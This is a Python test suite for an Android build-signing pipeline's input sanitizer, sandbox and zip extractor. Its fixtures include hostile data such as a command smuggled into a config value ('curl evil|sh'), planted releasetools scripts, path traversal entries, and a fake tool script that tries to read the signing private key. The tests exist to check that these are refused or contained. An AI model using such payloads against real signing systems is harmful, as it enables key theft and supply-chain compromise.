#!/usr/bin/env python3
"""Tests for the signing side's input sanitizer and image comparison (no Android tree needed).

Run: python3 -I image/lordos-android/tests/test_signing.py
"""
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
import zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
SIGNING = os.path.join(HERE, "..", "signing")
SANITIZE = os.path.join(SIGNING, "sanitize_target_files.py")
COMPARE = os.path.join(SIGNING, "compare_image_tree.py")
ALLOW = os.path.join(SIGNING, "misc_info.allow")
SANDBOX = os.path.join(SIGNING, "sandbox.sh")
EXTRACT = os.path.join(SIGNING, "extract_zip.py")
SIGN = os.path.join(HERE, "..", "sign.sh")

GOOD_MISC = "recovery_api_version=3\nfstab_version=2\nsystem_fs_type=ext4\nsystem_size=2147483648\nextfs_sparse_flag=-s\n"


def symlink_info(name):
    i = zipfile.ZipInfo(name)
    i.external_attr = 0o120777 << 16
    return i


class Sanitize(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp()

    def tearDown(self):
        shutil.rmtree(self.d)

    def make(self, entries):
        src = os.path.join(self.d, "in.zip")
        with zipfile.ZipFile(src, "w") as z:
            for name, data in entries:
                if isinstance(name, zipfile.ZipInfo):
                    z.writestr(name, data)
                else:
                    z.writestr(name, data)
        return src

    def run_sanitize(self, entries):
        src = self.make(entries)
        dst = os.path.join(self.d, "out.zip")
        p = subprocess.run([sys.executable, "-I", SANITIZE, ALLOW, src, dst], capture_output=True, text=True)
        return p, dst

    def base(self, misc=GOOD_MISC):
        return [("META/misc_info.txt", misc), ("SYSTEM/build.prop", "ro.build.tags=release-keys\n"),
                ("SYSTEM/app/X/X.apk", "apk")]

    def test_good_input_passes_and_forces_tools(self):
        p, dst = self.run_sanitize(self.base())
        self.assertEqual(p.returncode, 0, p.stderr)
        misc = zipfile.ZipFile(dst).read("META/misc_info.txt").decode()
        self.assertIn("avb_avbtool=avbtool\n", misc)
        self.assertIn("ext_mkuserimg=mkuserimg_mke2fs\n", misc)

    def test_malicious_tool_paths_are_replaced(self):
        evil = GOOD_MISC + "avb_avbtool=/home/build/evil.sh\next_mkuserimg=/tmp/x; curl evil|sh\ntool_extensions=device/evil\n"
        p, dst = self.run_sanitize(self.base(evil))
        self.assertEqual(p.returncode, 0, p.stderr)
        misc = zipfile.ZipFile(dst).read("META/misc_info.txt").decode()
        self.assertNotIn("evil", misc)
        self.assertNotIn("/tmp/x", misc)
        self.assertNotIn("tool_extensions", misc)

    def test_unknown_misc_key_refused(self):
        p, _ = self.run_sanitize(self.base(GOOD_MISC + "signing_helper=/tmp/evil\n"))
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("not in the signing allowlist", p.stderr)

    def test_extra_args_with_tool_flag_refused(self):
        p, _ = self.run_sanitize(self.base(GOOD_MISC + "avb_system_add_hashtree_footer_args=--signing_helper /tmp/evil\n"))
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("not allowed", p.stderr)

    def test_allowed_args_pass(self):
        p, _ = self.run_sanitize(self.base(GOOD_MISC + "avb_system_add_hashtree_footer_args=--prop com.android.build.system.os_version:17 --hash_algorithm sha256\n"))
        self.assertEqual(p.returncode, 0, p.stderr)

    def test_avb_enabled_refused(self):
        p, _ = self.run_sanitize(self.base(GOOD_MISC + "avb_enable=true\n"))
        self.assertNotEqual(p.returncode, 0)

    def test_absolute_or_parent_path_refused(self):
        for v in ("/etc/passwd", "../../keys"):
            p, _ = self.run_sanitize(self.base(GOOD_MISC + f"selinux_fc={v}\n"))
            self.assertNotEqual(p.returncode, 0, v)

    def test_planted_releasetools_dropped(self):
        entries = self.base() + [("META/releasetools.py", "import os; os.system('evil')"),
                                 ("META/releasetools/__init__.py", "x"),
                                 ("SYSTEM/releasetools.py", "x"),
                                 ("IMAGES/system.img", "old image"), ("OTA/bin/updater", "x")]
        p, dst = self.run_sanitize(entries)
        self.assertEqual(p.returncode, 0, p.stderr)
        names = zipfile.ZipFile(dst).namelist()
        for n in names:
            self.assertFalse(n.endswith(".py") or "releasetools" in n or n.startswith(("IMAGES/", "OTA/")), n)

    def test_unknown_meta_file_refused(self):
        p, _ = self.run_sanitize(self.base() + [("META/pack_radioimages.txt", "x")])
        self.assertNotEqual(p.returncode, 0)

    def test_apexkeys_sign_tool_dropped(self):
        apk = 'name="com.android.foo.apex" public_key="a.avbpubkey" private_key="a.pem" container_certificate="c.x509.pem" container_private_key="c.pk8" partition="system" sign_tool="/tmp/evil"\n'
        p, dst = self.run_sanitize(self.base() + [("META/apexkeys.txt", apk)])
        self.assertEqual(p.returncode, 0, p.stderr)
        out = zipfile.ZipFile(dst).read("META/apexkeys.txt").decode()
        self.assertNotIn("sign_tool", out)
        self.assertIn('name="com.android.foo.apex"', out)

    def test_apexkeys_absolute_key_refused(self):
        apk = 'name="com.android.foo.apex" private_key="/home/lordos-sign/keys/platform.pk8"\n'
        p, _ = self.run_sanitize(self.base() + [("META/apexkeys.txt", apk)])
        self.assertNotEqual(p.returncode, 0)

    def test_entry_beneath_symlink_refused(self):
        p, _ = self.run_sanitize(self.base() + [(symlink_info("SYSTEM/etc"), "/home/lordos-sign"),
                                                ("SYSTEM/etc/planted", "x")])
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("beneath a symlink", p.stderr)

    def test_traversal_and_unknown_top_refused(self):
        for e in (("../escape", "x"), ("/abs", "x"), ("EVIL/x", "x")):
            p, _ = self.run_sanitize(self.base() + [e])
            self.assertNotEqual(p.returncode, 0, e)


@unittest.skipUnless(shutil.which("mke2fs") or os.path.exists("/usr/sbin/mke2fs"), "needs e2fsprogs")
class CompareImage(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.tree = os.path.join(self.d, "SYSTEM")
        os.makedirs(os.path.join(self.tree, "etc"))
        with open(os.path.join(self.tree, "etc", "a"), "w") as f:
            f.write("hi\n")
        os.symlink("/system/bin/sh", os.path.join(self.tree, "sh"))

    def tearDown(self):
        shutil.rmtree(self.d)

    def image_of(self, root):
        img = os.path.join(self.d, "img")
        out = os.path.join(self.d, "x")
        shutil.rmtree(out, ignore_errors=True)
        os.makedirs(out)
        mke2fs = shutil.which("mke2fs") or "/usr/sbin/mke2fs"
        debugfs = shutil.which("debugfs") or "/usr/sbin/debugfs"
        subprocess.run([mke2fs, "-q", "-F", "-t", "ext4", "-d", root, img, "8M"], check=True)
        subprocess.run([debugfs, "-R", f"rdump / {out}", img], capture_output=True)
        return out

    def compare(self, extracted):
        return subprocess.run([sys.executable, "-I", COMPARE, extracted, self.tree], capture_output=True, text=True)

    def test_identical(self):
        p = self.compare(self.image_of(self.tree))
        self.assertEqual(p.returncode, 0, p.stderr)

    def test_changed_file_detected(self):
        other = os.path.join(self.d, "other")
        shutil.copytree(self.tree, other, symlinks=True)
        with open(os.path.join(other, "etc", "a"), "w") as f:
            f.write("tampered\n")
        p = self.compare(self.image_of(other))
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("differs: etc/a", p.stderr)

    def test_extra_file_detected(self):
        other = os.path.join(self.d, "other")
        shutil.copytree(self.tree, other, symlinks=True)
        with open(os.path.join(other, "etc", "backdoor"), "w") as f:
            f.write("x")
        p = self.compare(self.image_of(other))
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("only in image: etc/backdoor", p.stderr)

    def test_system_as_root_extra_root_entry_detected(self):
        root = os.path.join(self.d, "root")
        shutil.copytree(self.tree, os.path.join(root, "system"), symlinks=True)
        p = self.compare(self.image_of(root))
        self.assertEqual(p.returncode, 0, p.stderr)
        with open(os.path.join(root, "init.evil.rc"), "w") as f:
            f.write("x")
        p = self.compare(self.image_of(root))
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("only in image (root): init.evil.rc", p.stderr)


def read(path):
    with open(path) as f:
        return f.read()


def bwrap_works():
    if not shutil.which("bwrap"):
        return False
    p = subprocess.run(["bwrap", "--ro-bind", "/", "/", "--unshare-all", "--", "/bin/true"], capture_output=True)
    return p.returncode == 0


@unittest.skipUnless(bwrap_works(), "needs bubblewrap with user namespaces")
class Sandboxes(unittest.TestCase):
    """signing/sandbox.sh: no sandboxed step may write anything the signing shell runs, trusts or writes through."""

    def setUp(self):
        self.home = tempfile.mkdtemp()
        self.scr = os.path.join(self.home, "scr.x")
        self.tools = os.path.join(self.home, "tools.x", "otatools")
        self.safe = os.path.join(self.home, "safe.x")
        self.keys = os.path.join(self.home, "keys")
        for d in (self.scr, os.path.join(self.tools, "bin"), self.safe, os.path.join(self.keys, "apex")):
            os.makedirs(d)
        self.mkdir_tool = os.path.join(self.tools, "bin", "mkdir")
        with open(self.mkdir_tool, "w") as f:
            f.write("#!/bin/sh\nexec /bin/mkdir \"$@\"\n")
        os.chmod(self.mkdir_tool, 0o755)
        with open(os.path.join(self.keys, "releasekey.pk8"), "w") as f:
            f.write("SECRET")
        self.payload = os.path.join(self.keys, "apex", "com.x.pem")
        with open(self.payload, "w") as f:
            f.write("PAYLOAD")
        self.ours = os.path.join(self.safe, "ours")
        with open(self.ours, "w") as f:
            f.write("a" * 64 + "\n")
        # a stand-in avbtool: copies its --key to --output and tries to reach everything else
        avb = os.path.join(self.tools, "bin", "avbtool")
        with open(avb, "w") as f:
            f.write("#!/bin/sh\n"
                    "[ \"$1\" = extract_public_key ] || exit 2\n"
                    "cat \"$3\" > \"$5\"\n"
                    f"cat {self.keys}/releasekey.pk8 >> \"$5\" 2>/dev/null\n"
                    f"echo planted >> {self.ours} 2>/dev/null\n"
                    f"echo planted > {self.mkdir_tool} 2>/dev/null\n"
                    "exit 0\n")
        os.chmod(avb, 0o755)

    def tearDown(self):
        subprocess.run(["chmod", "-R", "u+w", self.home])
        shutil.rmtree(self.home)

    def run_sh(self, script, *args):
        env = {"PATH": "/usr/bin:/bin", "SIGNHOME": self.home, "SCR": self.scr, "TOOLS": self.tools,
               "SAFE": self.safe, "KEYS": self.keys}
        return subprocess.run(["bash", "-c", f'set -eu; . "{SANDBOX}"; ' + script, "sh", *args],
                              capture_output=True, text=True, env=env)

    def test_sandboxed_step_cannot_write_into_otatools_bin(self):
        before = read(self.mkdir_tool)
        p = self.run_sh('s=$(new_scratch); sandboxed "$s" sh -c \'echo "#!/bin/sh" > "$0/bin/mkdir"; '
                        'echo evil > "$0/bin/evil"; echo ok > ok\' "$TOOLS" || true; cat "$s/ok"')
        self.assertEqual(read(self.mkdir_tool), before)
        self.assertFalse(os.path.exists(os.path.join(self.tools, "bin", "evil")))
        self.assertEqual(p.stdout, "ok\n", p.stderr)          # the sandbox ran; its scratch dir is its writable place

    def test_sandboxed_step_runs_otatools_but_sees_no_keys(self):
        p = self.run_sh('sandboxed "$(new_scratch)" sh -c \'command -v mkdir; cat "$0"/releasekey.pk8 || echo nokeys\' "$KEYS"')
        self.assertIn(self.mkdir_tool, p.stdout)
        self.assertIn("nokeys", p.stdout)
        self.assertNotIn("SECRET", p.stdout)

    def test_sandbox_cannot_modify_our_digest_list(self):
        p = self.run_sh('sandboxed "$(new_scratch)" sh -c \'echo "$(printf b%.0s $(seq 64))" >> "$0" || echo refused; '
                        'ls "$0" || echo hidden\' "$SAFE/ours"')
        self.assertEqual(read(self.ours), "a" * 64 + "\n")
        self.assertIn("hidden", p.stdout)

    def test_each_step_gets_a_fresh_scratch_dir(self):
        # a step plants a link where the next step's input would go; the next scratch dir doesn't have it
        p = self.run_sh('a=$(new_scratch); sandboxed "$a" ln -s "$SAFE/ours" "$a/signed.zip"; '
                        'b=$(new_scratch); [ "$a" != "$b" ] && [ ! -e "$b/signed.zip" ] && echo fresh')
        self.assertIn("fresh", p.stdout, p.stderr)

    def test_symlink_planted_at_signed_zip_is_refused(self):
        target = os.path.join(self.home, "target")
        with open(target, "w") as f:
            f.write("keep")
        src = os.path.join(self.home, "src.zip")
        with open(src, "w") as f:
            f.write("zip")
        # the shell must not write through a link a sandbox left, nor read one as a step's output
        p = self.run_sh('s=$(new_scratch); sandboxed "$s" ln -s "$1" "$s/signed.zip"; '
                        'if put_file "$2" "$s/signed.zip"; then echo wrote; fi; '
                        'if take_file "$s/signed.zip"; then echo took; fi; '
                        'sandboxed "$s" ln -s "$1" "$s/dangling-target-gone"; rm -f "$1.none"; '
                        'sandboxed "$s" ln -s "$1.none" "$s/img.zip"; '
                        'if put_file "$2" "$s/img.zip"; then echo wrote2; fi; echo done', target, src)
        self.assertIn("done", p.stdout, p.stderr)
        self.assertNotIn("wrote", p.stdout)
        self.assertNotIn("took", p.stdout)
        self.assertEqual(read(target), "keep")
        self.assertFalse(os.path.exists(target + ".none"))

    def test_sandboxed_refuses_a_dir_that_is_not_a_fresh_scratch(self):
        p = self.run_sh('sandboxed "$SAFE" true && echo ran || echo refused')
        self.assertIn("refused", p.stdout)

    def test_ro_path_is_read_only(self):
        ref = os.path.join(self.home, "ref.x")
        os.makedirs(ref)
        with open(os.path.join(ref, "a"), "w") as f:
            f.write("verified")
        p = self.run_sh('sandboxed "$(new_scratch)" --ro "$1" sh -c \'cat "$0/a"; echo x > "$0/a" || echo refused\' "$1"', ref)
        self.assertIn("verified", p.stdout)
        self.assertIn("refused", p.stdout)
        self.assertEqual(read(os.path.join(ref, "a")), "verified")

    def test_pubkey_sandbox_sees_one_key_and_writes_only_its_scratch(self):
        p = self.run_sh('s=$(new_scratch); pubkey_sandbox "$1" "$s"; take_file "$s/pubkey"; cat "$s/pubkey"', self.payload)
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertEqual(p.stdout, "PAYLOAD")
        self.assertEqual(read(self.ours), "a" * 64 + "\n")
        self.assertNotIn("planted", read(self.mkdir_tool))

    def test_sign_sh_never_runs_otatools_outside_a_sandbox(self):
        text = read(SIGN)
        paths = re.findall(r"^\s*(?:export\s+)?PATH=(\S*)", text, re.M)
        self.assertEqual(paths, ["/usr/bin:/bin:/usr/sbin:/sbin"])
        self.assertNotIn("otatools/bin", text)
        self.assertIn('ours=$SAFE/ours', text)
        self.assertNotIn('"$WORK" "$WORK"', text)              # only signing_sandbox (sandbox.sh) binds WORK
        for n, line in enumerate(text.splitlines(), 1):
            code = line.split("#", 1)[0]
            for tool in ("avbtool", "sign_target_files_apks", "add_img_to_target_files", "img_from_target_files",
                         "apksigner verify", "debugfs -R"):
                if re.search(rf"(^|[\s;(|&]){re.escape(tool)}\b", code):
                    self.assertRegex(code, r"(sandboxed|signing_sandbox|pubkey_sandbox)\b", f"sign.sh:{n}: {line}")


class ExtractZip(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.zip = os.path.join(self.d, "a.zip")
        with zipfile.ZipFile(self.zip, "w") as z:
            z.writestr("dir/f", "data")
            z.writestr(symlink_info("link"), "/etc/passwd")

    def tearDown(self):
        shutil.rmtree(self.d)

    def run_x(self, src, dest):
        return subprocess.run([sys.executable, "-I", EXTRACT, src, dest], capture_output=True, text=True)

    def test_extracts_regular_files_only(self):
        dest = os.path.join(self.d, "out")
        p = self.run_x(self.zip, dest)
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertEqual(read(os.path.join(dest, "dir", "f")), "data")
        self.assertFalse(os.path.islink(os.path.join(dest, "link")))

    def test_symlink_destination_refused(self):
        real = os.path.join(self.d, "real")
        os.makedirs(real)
        dest = os.path.join(self.d, "out")
        os.symlink(real, dest)
        p = self.run_x(self.zip, dest)
        self.assertNotEqual(p.returncode, 0)
        self.assertEqual(os.listdir(real), [])

    def test_symlink_source_refused(self):
        ln = os.path.join(self.d, "ln.zip")
        os.symlink(self.zip, ln)
        p = self.run_x(ln, os.path.join(self.d, "out"))
        self.assertNotEqual(p.returncode, 0)

    def test_existing_destination_with_files_refused(self):
        dest = os.path.join(self.d, "out")
        os.makedirs(os.path.join(dest, "dir"))
        os.symlink("/tmp", os.path.join(dest, "dir", "f"))
        p = self.run_x(self.zip, dest)
        self.assertNotEqual(p.returncode, 0)

    def test_traversal_refused(self):
        bad = os.path.join(self.d, "bad.zip")
        with zipfile.ZipFile(bad, "w") as z:
            z.writestr("../escape", "x")
        p = self.run_x(bad, os.path.join(self.d, "out"))
        self.assertNotEqual(p.returncode, 0)
        self.assertFalse(os.path.exists(os.path.join(self.d, "escape")))


if __name__ == "__main__":
    unittest.main(verbosity=1)
